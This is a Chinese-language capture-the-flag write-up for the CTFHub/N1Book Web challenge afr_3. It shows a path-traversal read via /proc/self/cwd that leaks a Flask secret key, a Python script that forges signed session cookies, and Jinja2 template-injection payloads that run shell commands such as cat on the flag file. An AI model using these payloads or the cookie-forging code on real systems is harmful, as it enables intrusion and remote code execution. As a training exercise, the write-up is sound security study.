---
layout: null
---

{% raw %}

### 题目名称：afr-3

题目来源：CTFHub（原题：N1Book-第一章Web入门-任意文件读取漏洞-afr_3）

题目类别：Web

题目描述：

首页是一个提交名字的表单：

```html
<h1>Welcome to N1 Page</h1>
<form method="post" action="n1page">
Your name: <input name="n1code">
</form>
```

提交后跳转的页面里带一句提示：

```
Hello : xxx, why you don't look at our article?
```

article 指向 /article?name=article。

### 解题思路

/article 的 name 参数直接拼进 open()，是任意文件读取。但它有一句 if page.find('flag')>=0: page='notallowed.txt'，把带 flag 的路径换成别的文件。

不过它只拦了关键字，没拦路径穿越。用 ../../../../proc/self/cwd/ 就能绕到程序目录，读 server.py 拿到完整逻辑：程序 execfile('key.py') 然后 app.secret_key = key，key.py 也在同一目录，一起读出来就是 Flask 的签名密钥。

有了 secret key 就能伪造 session。n1page 里对 n1code 做了 replace 过滤（删掉点、下划线、花括号），但这个过滤只作用在 POST 参数上；而 session 里已经有值的时候不会被覆盖，模板又是拿 session['n1code'] 去 render_template_string 的。所以直接伪造一个带 SSTI payload 的 cookie，就能绕过过滤执行模板代码。

### 详细步骤

1. 试 /article?name=article，正常返回示例文章

2. 试读 /flag，被拦

    ```
    /article?name=/flag          →  no permission!
    /article?name=../flag        →  no permission!
    ```

3. 换个思路，用 /proc/self/cwd 拿源码

    ```
    /article?name=../../../../proc/self/cwd/server.py
    ```

    拿到 server.py，关键部分：

    ```python
    execfile('flag.py')
    execfile('key.py')
    FLAG = flag
    app.secret_key = key

    @app.route('/article', methods=['GET'])
    def article():
        page = request.args.get('name')
        if page.find('flag')>=0:
            page = 'notallowed.txt'
        template = open('/home/nu11111111l/articles/{}'.format(page)).read()
        return render_template('article.html', template=template)

    @app.route("/n1page", methods=["GET", "POST"])
    def n1page():
        n1code = request.form.get("n1code") or None
        if n1code is not None:
            n1code = n1code.replace(".","").replace("_","").replace("{","").replace("}","")
        if "n1code" not in session or session['n1code'] is None:
            session['n1code'] = n1code
        template = '''...Hello : %s...''' % session['n1code']
        return render_template_string(template)
    ```

4. 读 key.py

    ```
    /article?name=../../../../proc/self/cwd/key.py
    ```

    ```
    key = 'Drmhze6EPcv0fN_81Bj-nA'
    ```

5. 伪造 Flask session

    Flask 的 session cookie 是三段 base64url，用 secret_key 做 HMAC-SHA1 签名：

    ```python
    import hmac, hashlib, base64, json, struct, time
    SECRET = b'Drmhze6EPcv0fN_81Bj-nA'
    SALT   = b'cookie-session'

    def b64e(b): return base64.urlsafe_b64encode(b).rstrip(b'=')

    def dumps(obj, ts=None):
        if ts is None: ts = int(time.time())
        payload = b64e(json.dumps(obj, separators=(',',':')).encode())
        tsb = b64e(struct.pack('>I', ts))
        val = payload + b'.' + tsb
        key = hmac.new(SECRET, SALT, hashlib.sha1).digest()
        sig = hmac.new(key, val, hashlib.sha1).digest()
        return (val + b'.' + b64e(sig)).decode()
    ```

    时间戳是 4 字节大端整数，不是十进制字符串，写错了签名对不上，服务端会当成空 session。

6. 把 SSTI payload 放进 session，POST 到 /n1page

    ```python
    cookie = dumps({"n1code": "{{config}}"})
    ```

    带上这个 cookie POST 一个空的 n1code，服务端发现 session 里已有值就不覆盖，直接把 {{config}} 丢进 render_template_string，返回整个 Config，确认 SSTI 生效。

7. 换成命令执行

    ```
    {{lipsum.__globals__['os'].popen('id').read()}}
    ```

    返回 uid=0(root)，lipsum 是 Jinja2 内置函数，它的 __globals__ 里有 os 模块。

8. 找 flag

    ```
    {{lipsum.__globals__['os'].popen('pwd; ls -la').read()}}
    ```

    当前目录是 /home/sssssserver，里面有 flag.py。

    ```
    {{lipsum.__globals__['os'].popen('cat /home/sssssserver/flag.py').read()}}
    ```

    返回 flag = 'n1book{afr_3_solved}'，获得flag

### Payload

```
/article?name=../../../../proc/self/cwd/key.py
```

```
{{lipsum.__globals__['os'].popen('cat /home/sssssserver/flag.py').read()}}
```

（把第二段作为 session 里 n1code 的值，再用 secret_key 签名）

### flag

n1book{afr_3_solved}

### 总结&反思

{% endraw %}
